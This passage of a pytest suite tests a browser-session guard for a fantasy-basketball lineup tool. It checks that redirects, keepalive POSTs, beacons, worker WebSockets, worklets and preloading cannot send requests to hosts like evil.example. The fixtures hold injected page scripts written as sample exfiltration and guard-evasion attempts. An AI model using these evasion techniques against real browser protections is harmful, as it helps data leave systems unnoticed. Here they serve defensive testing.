        ("https:///evil.example/x", f"{EVIL}/x"),
        ("https:////evil.example/x", f"{EVIL}/x"),
        ("/\\evil.example/x", f"{EVIL}/x"),
    ],
)
def test_a_location_only_chrome_reads_as_another_host_is_judged_as_chrome_reads_it(
    home, proxy, location, resolved
):
    stub = Stub({TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): redirect(location)}, real=True)
    blocks: list = []
    alarms: list = []
    with (
        open_session(stub, proxy, blocks, alarms=alarms) as session,
        pytest.raises(FetchFailed, match="blocked by guard"),
    ):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert blocks == [("GET", resolved, "redirect: foreign host evil.example")]
    assert alarms == [True]
    assert no_trace_of("evil.example")


@pytest.mark.browser
def test_the_second_hop_of_a_redirect_chain_after_the_save_is_judged_too(home, proxy):
    first = f"{BASE}/nba/51006/9/hop"
    stub = Stub(
        {
            TEAM_URL: html(TEAM_HTML),
            ("POST", SAVE_URL): redirect(first),
            first: redirect(f"{EVIL}/second"),
        },
        real=True,
    )
    blocks: list = []
    with (
        open_session(stub, proxy, blocks) as session,
        pytest.raises(FetchFailed, match="blocked by guard"),
    ):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert f"TLS GET {first}" in LocalProxy.seen
    assert blocks == [("GET", f"{EVIL}/second", "redirect: foreign host evil.example")]
    assert no_trace_of("evil.example")


API_URL = f"{BASE}/nba/51006/9/api"
YIMG_URL = "https://s.yimg.com/lib/data.txt"


def page_fetching(credentials: str) -> str:
    """A team page whose script fetches API_URL (CORS mode) and writes the outcome
    to the title."""
    return (
        "<!doctype html><html><body><script>"
        f"fetch('/nba/51006/9/api', {{credentials: '{credentials}'}})"
        ".then((r) => r.text()).then((t) => { document.title = 'ok:' + t; },"
        " () => { document.title = 'failed'; });"
        "</script></body></html>"
    )


def run_page_fetch(stub: Stub, proxy: dict, **kwargs) -> tuple[str, list, list]:
    blocks: list = []
    sent: list = []
    with open_session(stub, proxy, blocks, on_request=lambda *r: sent.append(r)) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: session._run_script("document.title") != "")
        title = session._run_script("document.title")
    return title, blocks, sent


@pytest.mark.browser
@pytest.mark.parametrize(
    ("target", "reason"),
    [
        ("https://login.yahoo.com/?done=x", "redirect: login page"),
        (f"{EVIL}/api", "redirect: foreign host evil.example"),
    ],
)
def test_a_page_scripts_credentialed_fetch_redirected_off_the_fantasy_host_never_leaves(
    home, proxy, target, reason
):
    # Leaving its origin, Chrome restarts a CORS-mode request without
    # redirectedRequestId, and Playwright never routes it: only the hop guard's
    # networkId memory sees that this is a hop.
    stub = Stub({TEAM_URL: html(page_fetching("include")), API_URL: redirect(target)}, real=True)
    title, blocks, _ = run_page_fetch(stub, proxy)
    assert title == "failed"
    assert f"TLS GET {API_URL}" in LocalProxy.seen  # a real server's redirect
    assert ("GET", target, reason) in blocks
    assert no_trace_of(target.split("/")[2])


@pytest.mark.browser
def test_a_page_scripts_fetch_redirected_to_an_allowed_yahoo_host_still_loads(home, proxy):
    stub = Stub(
        {
            TEAM_URL: html(page_fetching("same-origin")),
            API_URL: redirect(YIMG_URL),
            YIMG_URL: (200, {"Access-Control-Allow-Origin": "*"}, "fine"),
        },
        real=True,
    )
    title, blocks, sent = run_page_fetch(stub, proxy)
    assert title == "ok:fine"
    assert blocks == []
    assert f"TLS GET {YIMG_URL}" in LocalProxy.seen
    assert sent.count(("GET", YIMG_URL)) == 1  # let out by the hop guard, once


@pytest.mark.browser
def test_a_page_scripts_preflighted_fetch_to_an_allowed_yahoo_host_still_loads(home, proxy):
    # A custom header makes Chrome send a CORS preflight first. Its pause looks like
    # the fetch (resourceType XHR); Playwright answers it itself, so it never leaves.
    page = (
        "<!doctype html><html><body><script>"
        f"fetch('{YIMG_URL}', {{credentials: 'include', headers: {{'X-Probe': '1'}}}})"
        ".then((r) => r.text()).then((t) => { document.title = 'ok:' + t; },"
        " () => { document.title = 'failed'; });"
        "</script></body></html>"
    )
    cors = {"Access-Control-Allow-Origin": BASE, "Access-Control-Allow-Credentials": "true"}
    stub = Stub({TEAM_URL: html(page), YIMG_URL: (200, cors, "fine")}, real=True)
    title, blocks, sent = run_page_fetch(stub, proxy)
    assert title == "ok:fine"
    assert blocks == []
    assert f"TLS OPTIONS {YIMG_URL}" not in LocalProxy.seen
    assert sent.count(("GET", YIMG_URL)) == 1


DROP_URL = f"{BASE}/nba/51006/9/dropplayer"
OTHER_URL = f"{BASE}/nba/51006/9/other"
SRC_URL = f"{BASE}/nba/51006/9/src"
LOGIN_HOP = "https://login.yahoo.com/?done=x"


def leave_page_sending(script: str, stub_pages: dict) -> tuple[Stub, str]:
    """A team page that runs ``script`` on pagehide; the session then loads another."""
    page = TEAM_HTML.replace(
        "</body>", f"<script>addEventListener('pagehide', () => {{ {script} }});</script></body>"
    )
    stub = Stub({TEAM_URL: html(page), OTHER_URL: html(TEAM_HTML), **stub_pages}, real=True)
    return stub, page


def run_leaving(stub: Stub, proxy: dict, until) -> tuple[list, list, list]:
    blocks: list = []
    alarms: list = []
    sent: list = []
    with open_session(
        stub, proxy, blocks, alarms=alarms, on_request=lambda *r: sent.append(r)
    ) as session:
        session.fetch(TEAM_URL)
        session.fetch(OTHER_URL)  # pagehide fires on the team page
        pump_until(session, lambda: until(blocks))
        session._wait(300)  # nothing else may follow
    return blocks, alarms, sent


@pytest.mark.browser
@pytest.mark.parametrize(
    "script",
    [
        f"fetch('{DROP_URL}', {{method: 'POST', body: 'pid=1', keepalive: true, credentials: 'include'}});",
        f"navigator.sendBeacon('{DROP_URL}', 'pid=1');",
    ],
    ids=["keepalive-fetch", "beacon"],
)
def test_a_post_sent_as_the_page_goes_away_never_leaves(home, proxy, script):
    # Chrome sends it from the browser process with no networkId; Playwright never
    # routes such a pause, so only the hop guard can stop it.
    stub, _ = leave_page_sending(script, {("POST", DROP_URL): html("dropped")})
    blocks, alarms, _ = run_leaving(stub, proxy, lambda b: b)
    assert stub.posts == []  # the real server never had it
    assert blocks == [("POST", DROP_URL, "unrouted POST (a keepalive fetch or beacon)")]
    assert alarms == [True]


FRAMES = 5


@pytest.mark.browser
@pytest.mark.parametrize(
    "send",
    [
        f"fetch('{DROP_URL}', {{method: 'POST', body: 'pid=1', keepalive: true, credentials: 'include'}});",
        f"navigator.sendBeacon('{DROP_URL}', 'pid=1');",
    ],
    ids=["keepalive-fetch", "beacon"],
)
def test_a_post_from_a_frame_that_is_gone_never_leaves(home, proxy, send):
    # Its pause has a networkId, but Playwright finds no frame for it and continues
    # it without routing it: only the hop guard's judgement of a first request
    # stops it.
    frame = f"{send} parent.document.body.removeChild(frameElement);"
    page = TEAM_HTML.replace(
        "</body>",
        f"<script>for (let i = 0; i < {FRAMES}; i++) {{"
        " const f = document.createElement('iframe');"
        f' f.srcdoc = "<script>{frame}</scr" + "ipt>"; document.body.appendChild(f); }}'
        "</script></body>",
    )
    stub = Stub({TEAM_URL: html(page), ("POST", DROP_URL): html("dropped")}, real=True)
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: len(blocks) == FRAMES)
        session._wait(300)
    assert stub.posts == []
    assert blocks == [("POST", DROP_URL, "POST is not a navigation")] * FRAMES


@pytest.mark.browser
def test_a_keepalive_read_sent_as_the_page_goes_away_is_judged_and_so_is_its_hop(home, proxy):
    script = f"fetch('{SRC_URL}', {{keepalive: true, credentials: 'include'}});"
    stub, _ = leave_page_sending(script, {SRC_URL: redirect(LOGIN_HOP)})
    blocks, _, sent = run_leaving(stub, proxy, lambda b: b)
    assert f"TLS GET {SRC_URL}" in LocalProxy.seen  # an allowed read: it left
    assert sent.count(("GET", SRC_URL)) == 1  # and is logged once
    assert blocks == [("GET", LOGIN_HOP, "unrouted: login page")]
    assert no_trace_of("login.yahoo.com")


# A cross-process frame: s.yimg.com is another site, so Chrome runs it in a process
# and a CDP target of its own, whose requests never pause in the page's session.
YIMG_FRAME = "https://s.yimg.com/lib/frame.html"
INNER_URL = f"{BASE}/nba/51006/9/inner"
KEEPALIVE_POST = (
    f"fetch('{DROP_URL}', {{method: 'POST', body: 'pid=1', keepalive: true,"
    " credentials: 'include'});"
)
BEACON = f"navigator.sendBeacon('{DROP_URL}', 'pid=1');"


def page_with_yimg_frame(frame_script: str, extra: dict | None = None) -> Stub:
    """A team page holding an s.yimg.com frame that runs ``frame_script``; real servers."""
    frame = f"<html><body>frame<script>{frame_script}</script></body></html>"
    page = TEAM_HTML.replace("</body>", f"<iframe src='{YIMG_FRAME}'></iframe></body>")
    pages = {
        TEAM_URL: html(page),
        OTHER_URL: html(TEAM_HTML),
        YIMG_FRAME: html(frame),
        ("POST", DROP_URL): html("dropped"),
        **(extra or {}),
    }
    return Stub(pages, real=True)


def frames_that_post_and_go(send: str) -> str:
    """A script adding FRAMES frames that each send, then remove themselves."""
    frame = f"{send} parent.document.body.removeChild(frameElement);"
    return (
        f"for (let i = 0; i < {FRAMES}; i++) {{"
        " const f = document.createElement('iframe');"
        f' f.srcdoc = "<script>{frame}</scr" + "ipt>"; document.body.appendChild(f); }}'
    )


@pytest.mark.browser
@pytest.mark.parametrize("send", [KEEPALIVE_POST, BEACON], ids=["keepalive-fetch", "beacon"])
def test_a_cross_process_frames_post_as_the_page_goes_away_never_leaves(home, proxy, send):
    # Sent from the frame's pagehide after its target is gone: no target's session
    # sees it, only the browser-wide one.
    ready = f"{BASE}/nba/51006/9/ready"
    script = f"addEventListener('pagehide', () => {{ {send} }}); fetch('{ready}');"
    stub = page_with_yimg_frame(script, {ready: html("ready")})
    blocks: list = []
    alarms: list = []
    with open_session(stub, proxy, blocks, alarms=alarms) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: f"TLS GET {ready}" in LocalProxy.seen)  # the frame ran
        session.fetch(OTHER_URL)  # pagehide fires in the frame
        pump_until(session, lambda: blocks)
        session._wait(300)  # nothing else may follow
    assert f"TLS GET {ready}" in LocalProxy.seen
    assert stub.posts == []
    assert blocks == [("POST", DROP_URL, "unrouted POST (a keepalive fetch or beacon)")]
    assert alarms == [True]


@pytest.mark.browser
@pytest.mark.parametrize("send", [KEEPALIVE_POST, BEACON], ids=["keepalive-fetch", "beacon"])
@pytest.mark.parametrize("nested", [False, True], ids=["in-the-frame", "in-a-frame-nested-in-it"])
def test_a_post_from_a_frame_a_cross_process_frame_removes_never_leaves(home, proxy, send, nested):
    # Playwright finds no frame for it and continues it unrouted: only the hop
    # guard held in the cross-process frame's own target (or, nested, in the
    # target of the fantasy frame inside it) stops it.
    script = frames_that_post_and_go(send)
    extra = {}
    if nested:
        extra = {INNER_URL: html(f"<html><body><script>{script}</script></body></html>")}
        script = f"const f = document.createElement('iframe'); f.src = '{INNER_URL}';"
        script += " document.body.appendChild(f);"
    stub = page_with_yimg_frame(script, extra)
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: len(blocks) == FRAMES)
        session._wait(300)
    assert stub.posts == []
    assert blocks == [("POST", DROP_URL, "POST is not a navigation")] * FRAMES


def page_removing_a_yimg_frame(frame_script: str, when: str) -> Stub:
    """A team page that adds an s.yimg.com frame running ``frame_script`` and removes
    it ``when`` it loads or posts a message, then stays; real servers."""
    remove = "f.onload = () => f.remove();"
    if when == "message":
        remove = "addEventListener('message', () => f.remove());"
    script = (
        f"const f = document.createElement('iframe'); f.src = '{YIMG_FRAME}';"
        f" {remove} document.body.appendChild(f);"
    )
    frame = f"<html><body>frame<script>{frame_script}</script></body></html>"
    pages = {
        TEAM_URL: html(TEAM_HTML.replace("</body>", f"<script>{script}</script></body>")),
        YIMG_FRAME: html(frame),
        ("POST", DROP_URL): html("dropped"),
    }
    return Stub(pages, real=True)


@pytest.mark.browser
@pytest.mark.parametrize("send", [KEEPALIVE_POST, BEACON], ids=["keepalive-fetch", "beacon"])
@pytest.mark.parametrize(
    ("frame_script", "when"),
    [
        ("addEventListener('pagehide', () => {{ {send} }});", "load"),
        ("{send} parent.postMessage('go', '*');", "message"),
    ],
    ids=["on-pagehide", "then-asks-to-go"],
)
def test_a_post_from_a_cross_process_frame_the_page_removes_never_leaves(
    home, proxy, send, frame_script, when
):
    # The page stays; its frame's target goes, and with it that session's answer.
    # The browser-wide session judges the POST itself.
    stub = page_removing_a_yimg_frame(frame_script.format(send=send), when)
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: blocks)
        session._wait(1500)  # whatever else would follow
    assert stub.posts == []
    assert blocks and {block[:2] for block in blocks} == {("POST", DROP_URL)}


@pytest.mark.browser
@pytest.mark.parametrize(
    "send",
    [KEEPALIVE_POST, f"new Image().src = '{DROP_URL}?pid=1';"],
    ids=["post", "action-read"],
)
def test_a_cross_process_frame_sent_to_a_fantasy_page_is_still_guarded(home, proxy, send):
    # The frame moves back into the page's process under no target session's
    # Fetch: only the browser-wide session pauses its requests.
    point = f"setTimeout(() => document.querySelector('iframe').src = '{INNER_URL}', 300);"
    stub = page_with_yimg_frame(
        "",
        {
            TEAM_URL: html(
                TEAM_HTML.replace(
                    "</body>",
                    f"<iframe src='{YIMG_FRAME}'></iframe><script>{point}</script></body>",
                )
            ),
            INNER_URL: html(f"<html><body><script>{send}</script></body></html>"),
            f"{DROP_URL}?pid=1": html("dropped"),
        },
    )
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: f"TLS GET {INNER_URL}" in LocalProxy.seen and blocks)
        session._wait(1500)
    assert f"TLS GET {INNER_URL}" in LocalProxy.seen  # the fantasy page itself is a read
    assert stub.posts == [] and f"GET {DROP_URL}?pid=1" not in stub.seen
    assert blocks and {block[1].split("?")[0] for block in blocks} == {DROP_URL}


WS_FANTASY = "wss://basketball.fantasysports.yahoo.com/nba/51006/9/ws"
WS_OFF_YAHOO = "wss://evil.example/ws"
WORKER_READY = f"{BASE}/nba/51006/9/worker-ran"
# A worker's script: open a WebSocket to the fantasy host and one off Yahoo, then
# say it ran, and which socket constructors it still had, through an allowed read.
SOCKETS_WORKER = (
    f"try {{ new WebSocket('{WS_FANTASY}'); }} catch (e) {{}}"
    f" try {{ new WebSocket('{WS_OFF_YAHOO}'); }} catch (e) {{}}"
    f" fetch('{WORKER_READY}?' + [typeof WebSocket, typeof WebSocketStream,"
    " typeof WebTransport].join('-'));"
)
WORKER_URL = f"{BASE}/nba/51006/9/worker.js"
YIMG_WORKER_URL = "https://s.yimg.com/lib/worker.js"


def js(body: str) -> tuple[int, dict[str, str], str]:
    return 200, {"Content-Type": "text/javascript"}, body


def worker_ran(stub: Stub) -> list[str]:
    """What each worker that ran reported: its socket constructors' types."""
    return [seen.split("?", 1)[1] for seen in stub.seen if seen.startswith(f"GET {WORKER_READY}?")]


STARTER_RAN = f"{BASE}/nba/51006/9/starter-ran"


def start_worker(constructor: str, url: str) -> str:
    """A script that starts a worker on ``url`` through ``constructor``, then says
    through an allowed read whether it could: ``started``, or the error's name."""
    return (
        f"let made = 'started'; try {{ new ({constructor})('{url}'); }}"
        f" catch (e) {{ made = e.name; }} fetch('{STARTER_RAN}?' + made);"
    )


BLANK_FRAMES_WORKER = (
    "(() => { const f = document.createElement('iframe'); document.body.appendChild(f);"
    " return f.contentWindow.Worker; })()"
)


@pytest.mark.browser
@pytest.mark.parametrize("started_by", ["page", "yimg-frame", "worker", "blank-iframe", "popup"])
def test_no_dedicated_worker_runs_so_none_opens_a_websocket(home, proxy, started_by):
    # Neither Fetch nor Playwright's route_web_socket sees a worker's WebSocket, and
    # Playwright lets a worker run before the hop guard can hold it: no frame has a
    # Worker constructor (a fresh realm's included). Real servers.
    pages = {WORKER_URL: js(SOCKETS_WORKER), YIMG_WORKER_URL: js(SOCKETS_WORKER)}
    constructor, url = "Worker", WORKER_URL
    if started_by == "yimg-frame":
        url = YIMG_WORKER_URL
    elif started_by == "worker":
        # A worker that would start a worker: with no Worker in any frame, neither
        # starts, so no worker's worker opens a socket.
        url = f"{BASE}/nba/51006/9/outer.js"
        pages[url] = js(f"new Worker('{WORKER_URL}');")
    elif started_by == "blank-iframe":
        constructor = BLANK_FRAMES_WORKER
    elif started_by == "popup":
        # A popup that didn't open is a RangeError, never the TypeError expected.
        constructor = (
            "(() => { const w = window.open();"
            " if (!w) throw new RangeError('no popup'); return w.Worker; })()"
        )
    script = start_worker(constructor, url)
    if started_by == "yimg-frame":
        stub = page_with_yimg_frame(script, pages)
    else:
        page = TEAM_HTML.replace("</body>", f"<script>{script}</script></body>")
        stub = Stub({TEAM_URL: html(page), **pages}, real=True)
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any(STARTER_RAN in seen for seen in stub.seen))
        session._wait(1500)  # a worker's handshake would have come by now
    assert [seen for seen in LocalProxy.seen if "/ws" in seen or "evil.example" in seen] == []
    assert worker_ran(stub) == []
    assert [seen for seen in stub.seen if STARTER_RAN in seen] == [f"GET {STARTER_RAN}?TypeError"]


STREAMS_RAN = f"{BASE}/nba/51006/9/streams-ran"
# Opens a WebSocketStream and a WebTransport to the fantasy host and off Yahoo, then
# says through an allowed read what each constructor was and what each attempt did.
OPEN_STREAMS = (
    "const got = [typeof WebSocketStream, typeof WebTransport];"
    f" try {{ new WebSocketStream('{WS_FANTASY}'); got.push('made'); }}"
    " catch (e) { got.push(e.name); }"
    f" try {{ new WebSocketStream('{WS_OFF_YAHOO}'); }} catch (e) {{}}"
    f" try {{ new WebTransport('{BASE}/nba/51006/9/wt'); got.push('made'); }}"
    " catch (e) { got.push(e.name); }"
    " try { new WebTransport('https://evil.example/wt'); } catch (e) {}"
    f" fetch('{STREAMS_RAN}?' + got.join('-'));"
)


@pytest.mark.browser
@pytest.mark.parametrize("where", ["page", "yimg-frame"])
def test_no_frame_opens_a_websocket_stream_or_web_transport(home, proxy, where):
    # route_web_socket replaces only WebSocket, so WebSocketStream and WebTransport
    # must be gone from every frame: no handshake reaches any server. Real servers.
    if where == "page":
        page = TEAM_HTML.replace("</body>", f"<script>{OPEN_STREAMS}</script></body>")
        stub = Stub({TEAM_URL: html(page)}, real=True)
    else:
        stub = page_with_yimg_frame(OPEN_STREAMS)
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any(STREAMS_RAN in seen for seen in stub.seen))
        session._wait(1500)  # a handshake would have come by now
    leaks = ("/ws", "/wt", "evil.example")
    assert [seen for seen in LocalProxy.seen if any(leak in seen for leak in leaks)] == []
    reports = [seen for seen in stub.seen if STREAMS_RAN in seen]
    assert reports == [f"GET {STREAMS_RAN}?undefined-undefined-TypeError-TypeError"]


@pytest.mark.browser
def test_a_cross_process_frame_still_runs_and_its_reads_go_out(home, proxy):
    # Held until its requests pause in the hop guard, then let run: never left held.
    read = f"{BASE}/nba/51006/9/data"
    script = f"fetch('{read}', {{credentials: 'include'}});"
    stub = page_with_yimg_frame(script, {read: html("data")})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: f"TLS GET {read}" in LocalProxy.seen)
    assert f"TLS GET {read}" in LocalProxy.seen and blocks == []


def speculation(rule: str, links: str = "") -> str:
    return f"{links}<script type='speculationrules'>{rule}</script>"


@pytest.mark.browser
@pytest.mark.parametrize(
    ("markup", "target"),
    [
        (
            speculation(f'{{"prefetch": [{{"source": "list", "urls": ["{DROP_URL}?pid=1"]}}]}}'),
            f"{DROP_URL}?pid=1",
        ),
        (
            speculation(f'{{"prerender": [{{"source": "list", "urls": ["{DROP_URL}?pid=1"]}}]}}'),
            f"{DROP_URL}?pid=1",
        ),
        (
            speculation(
                '{"prefetch": [{"where": {"href_matches": "/*"}, "eagerness": "immediate"}]}',
                f"<a href='{TEAM_URL}/startactiveplayers?crumb=Z'>start active</a>",
            ),
            f"{TEAM_URL}/startactiveplayers?crumb=Z",
        ),
    ],
    ids=["prefetch", "prerender", "immediate-document-rule"],
)
def test_speculative_preloading_never_reaches_the_origin(home, proxy, markup, target):
    # Chrome would fetch it from the browser process, or a target of its own, with
    # the cookies, past every guard: the profile has preloading off.
    page = TEAM_HTML.replace("</body>", f"{markup}</body>")
    stub = Stub({TEAM_URL: html(page), target: html("acted")}, real=True)
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        session._wait(3000)  # it went out within a second when preloading was on
    assert f"TLS GET {target}" not in LocalProxy.seen
    assert f"GET {target}" not in stub.seen


# A fresh realm: a blank frame's window, read before any of its scripts could run.
BLANK_FRAMES_WINDOW = (
    "(() => { const f = document.createElement('iframe'); document.body.appendChild(f);"
    " return f.contentWindow; })()"
)
REALMS = {"page": "globalThis", "yimg-frame": "globalThis", "blank-iframe": BLANK_FRAMES_WINDOW}


def run_in_realm(where: str, script: str, pages: dict) -> Stub:
    """A team page whose ``where`` realm runs ``script`` (which reads ``g``); real servers."""
    script = f"const g = {REALMS[where]}; {script}"
    if where == "yimg-frame":
        return page_with_yimg_frame(script, pages)
    page = TEAM_HTML.replace("</body>", f"<script>{script}</script></body>")
    return Stub({TEAM_URL: html(page), **pages}, real=True)


WORKLETS_RAN = f"{BASE}/nba/51006/9/worklets-ran"
WORKLET_URL = f"{BASE}/nba/51006/9/worklet.js"
# Reads every worklet entry point (gone where absent too: nothing may add one later)
# and the APIs that start a worklet without ``addModule`` (absent from this Chrome),
# tries to start an AudioWorklet and a paint worklet, then says what it found and
# what each start did through an allowed read.
START_WORKLETS = (
    "const ctx = new g.AudioContext();"
    " const fixed = (o, n) => Object.getOwnPropertyDescriptor(o, n)?.configurable === false;"
    " const got = [typeof g.AudioWorklet, typeof g.Worklet.prototype.addModule,"
    " typeof ctx.audioWorklet, typeof g.CSS.paintWorklet, fixed(g.CSS, 'animationWorklet'),"
    " fixed(g.CSS, 'layoutWorklet'), typeof g.sharedStorage, typeof g.navigator.runAdAuction,"
    " typeof g.navigator.joinAdInterestGroup];"
    f" try {{ ctx.audioWorklet.addModule('{WORKLET_URL}?audio'); got.push('started'); }}"
    " catch (e) { got.push(e.name); }"
    f" try {{ g.CSS.paintWorklet.addModule('{WORKLET_URL}?paint'); got.push('started'); }}"
    " catch (e) { got.push(e.name); }"
    f" fetch('{WORKLETS_RAN}?' + got.join('-'));"
)


@pytest.mark.browser
@pytest.mark.parametrize("where", list(REALMS))
def test_no_frame_starts_a_worklet_so_none_raises_an_alert(home, proxy, where):
    # Chrome won't let the hop guard hold a worklet's target: it ran anyway and was
    # reported as an alarming block, a guard: notification. No frame can start one.
    stub = run_in_realm(where, START_WORKLETS, {WORKLET_URL: js("0;")})
    blocks: list = []
    alarms: list = []
    with open_session(stub, proxy, blocks, alarms=alarms) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any(WORKLETS_RAN in seen for seen in stub.seen))
        session._wait(1500)  # a worklet's target would have attached by now
    reports = [seen for seen in stub.seen if WORKLETS_RAN in seen]
    expected = (
        "undefined-undefined-undefined-undefined-true-true-undefined-undefined-undefined"
        "-TypeError-TypeError"
    )
    assert reports == [f"GET {WORKLETS_RAN}?{expected}"]
    assert [seen for seen in LocalProxy.seen if WORKLET_URL in seen] == []
    assert [block for block in blocks if block[0] == "TARGET"] == []
    assert True not in alarms


@pytest.mark.browser
def test_an_init_script_removal_that_throws_never_stops_the_rest(home, proxy):
    # The init script run on a stand-in global with no CSS or BaseAudioContext and a
    # frozen Worklet.prototype: each of those removals throws, and every other runs.
    stand_in = "{Worklet: {prototype: Object.freeze({addModule: 1})}, Worker: 1, RTCRtpSender: 1}"
    script = (
        f"(() => {{ const g = {stand_in};"
        f" Function('globalThis', {json.dumps(session_mod.NO_UNGUARDED_APIS_JS)})(g);"
        " return [g.Worklet.prototype.addModule, typeof g.Worker, typeof g.RTCRtpSender,"
        " Object.getOwnPropertyDescriptor(g, 'AudioWorklet').configurable].join('-'); })()"
    )
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        assert session._run_script(script) == "1-undefined-undefined-false"


CHECK_HOST = "lineups-agent.invalid"
# Each removal the init script makes, as it appears there, and the name the startup
# check gives it: a global, a property, and a getter left on its prototype.
REMOVALS = {
    "WebTransport": "'WebTransport', ",
    "CSS.paintWorklet": "[globalThis.CSS, 'paintWorklet'], ",
    "BaseAudioContext.prototype.audioWorklet": (
        "[globalThis.BaseAudioContext?.prototype, 'audioWorklet'], "
    ),
}


@pytest.mark.browser
@pytest.mark.parametrize("left", list(REMOVALS))
def test_an_init_script_that_leaves_one_api_in_place_starts_no_session(
    home, proxy, monkeypatch, left
):
    script = session_mod.NO_UNGUARDED_APIS_JS
    assert REMOVALS[left] in script
    monkeypatch.setattr(session_mod, "NO_UNGUARDED_APIS_JS", script.replace(REMOVALS[left], ""))
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    with pytest.raises(UnguardedApisPresent) as raised:
        open_session(stub, proxy).__enter__()
    assert raised.value.present == [left]
    assert f"can reach {left}, which send" in str(raised.value)
    # Its page was answered locally, and nothing else went to Yahoo.
    assert stub.seen == [] and not any(CHECK_HOST in seen for seen in LocalProxy.seen)
    with ProfileLock(paths.profile_dir("h2h")):  # Chrome is shut and the profile freed
        pass


@pytest.mark.browser
def test_a_check_page_that_is_no_secure_context_starts_no_session(home, proxy, monkeypatch):
    # Plain http hides WebTransport, the worklets and the rest whether removed or not.
    monkeypatch.setattr(session_mod, "STARTUP_CHECK_URL", f"http://{CHECK_HOST}/")
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    with pytest.raises(UnguardedApisPresent) as raised:
        open_session(stub, proxy).__enter__()
    assert raised.value.present == ["(the check page is no secure context)"]
    assert stub.seen == [] and not any(CHECK_HOST in seen for seen in LocalProxy.seen)


class _ArgsPlaywright:
    """sync_playwright() whose Chrome also gets ``args``, after the session's own."""

    def __init__(self, *args: str) -> None:
        self.args = list(args)

    def start(self):
        playwright = real_sync_playwright().start()
        launch = playwright.chromium.launch_persistent_context

        def logged(profile, **options):
            return launch(profile, **{**options, "args": [*options.get("args", []), *self.args]})

        chromium = SimpleNamespace(launch_persistent_context=logged)
        return SimpleNamespace(chromium=chromium, stop=playwright.stop)


class _NetLoggedPlaywright(_ArgsPlaywright):
    """sync_playwright() whose Chrome writes a net log to ``path`` and resolves no host
    (every lookup fails inside Chrome, so none leaves the machine, while the log still
    records each one Chrome asks for)."""

    def __init__(self, path: Path) -> None:
        super().__init__(f"--log-net-log={path}", "--host-resolver-rules=MAP * ~NOTFOUND")


def _looked_up_or_connected(netlog: Path) -> set[str]:
    """Every host Chrome's net log shows it resolving or connecting to, preconnects
    included (``host`` params, and the URL of each preconnect)."""
    text = netlog.read_text()
    try:
        log = json.loads(text)
    except ValueError:  # Chrome may stop before closing the JSON
        log = json.loads(text.rstrip().rstrip(",") + "]}")
    assert log["events"]  # Chrome wrote it, and it was read
    hosts: set[str] = set()
    for event in log["events"]:
        params = event.get("params") or {}
        if isinstance(params.get("host"), str):
            hosts.add(params["host"].rsplit(":", 1)[0])
        if params.get("is_preconnect") and isinstance(params.get("url"), str):
            hosts.add(params["url"].split("/")[2])
    return hosts


@pytest.mark.browser
@pytest.mark.parametrize("preloading", [1, 2], ids=["on", "off"])
def test_the_check_pages_host_is_never_looked_up_or_connected_to(home, monkeypatch, preloading):
    # With preloading on, loading the check page made Chrome look up and preconnect to
    # its host, outside every guard: the setting is now asked before any page loads.
    netlog = home / "netlog.json"
    playwright = _NetLoggedPlaywright(netlog)
    monkeypatch.setattr(session_mod, "sync_playwright", lambda: playwright)
    monkeypatch.setattr(session_mod, "NO_PRELOADING", preloading)
    session = BrowserSession("h2h", OWN, FAST, sleep=lambda s: None)
    if preloading == 1:  # the profile's setting left on
        with pytest.raises(PreloadingOn):
            session.__enter__()
        assert CHECK_HOST not in netlog.read_text()  # its page never loaded
    else:
        with session:
            pass
    assert CHECK_HOST not in _looked_up_or_connected(netlog)


# A form beside the lineup's, as every Yahoo page the session reads has (a search box, a
# filter): with Autofill on, Chrome sends Google its signature as the page loads.
FORMS_HTML = TEAM_HTML.replace(
    "<body>",
    '<body><form action="/search"><input name="p" type="search"></form>'
    '<form><input name="a"><input name="b"><input name="c"></form>',
)


@pytest.mark.browser
def test_a_sessions_chrome_looks_up_or_connects_to_no_host_of_its_own(home, monkeypatch):
    # Left on, Safe Browsing fetches its key from www.gstatic.com at launch, and Autofill
    # sends each form's signature to content-autofill.googleapis.com: outside every guard.
    netlog = home / "netlog.json"
    playwright = _NetLoggedPlaywright(netlog)
    monkeypatch.setattr(session_mod, "sync_playwright", lambda: playwright)
    stub = Stub({TEAM_URL: html(FORMS_HTML)})
    session = BrowserSession("h2h", OWN, FAST, sleep=lambda s: None, before_guard=stub.install)
    with session:
        assert "roster-edit-form" in session.fetch(TEAM_URL).html
        session._wait(2000)  # Autofill asks within a few hundred ms of the load
    assert stub.seen == [f"GET {TEAM_URL}"]  # the read itself was answered here
    assert _looked_up_or_connected(netlog) == set()


SEED_STUDY = "LineupsAgentTestStudy"


def _proto(number: int, value: int | str | bytes) -> bytes:
    """One protobuf field: a varint for an int, length-delimited otherwise."""

    def varint(n: int) -> bytes:
        out = b""
        while True:
            low, n = n & 0x7F, n >> 7
            out += bytes([low | (0x80 if n else 0)])
            if not n:
                return out

    if isinstance(value, int):
        return varint(number << 3) + varint(value)
    data = value.encode() if isinstance(value, str) else value
    return varint(number << 3 | 2) + varint(len(data)) + data


def write_variations_seed(path: Path) -> None:
    """A variations seed in the JSON ``--variations-test-seed-path`` reads: one study,
    on for every platform, that turns a feature on, as one Google serves would. It is
